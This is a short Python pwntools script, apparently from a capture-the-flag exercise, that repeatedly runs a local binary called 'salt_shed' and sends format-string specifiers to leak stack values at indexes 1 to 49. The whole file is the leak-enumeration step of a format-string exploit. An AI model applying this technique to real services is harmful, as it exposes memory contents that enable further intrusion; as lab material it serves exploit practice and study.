from pwn import *
 
context.binary = elf = ELF("./salt_shed")

context.log_level="error"

for i in range(1,50):
	p = process("./salt_shed")
	p.recv()
	p.sendline(b"1")
	p.recv()
	p.sendline(f"%{i}$p")
	p.recv()
	p.sendline(b"2")
	leakedstack = p.recv().split(b"\n")[1].split(b" ")[3]
	print(f"Leaked index {i}: {leakedstack}")
	p.close()
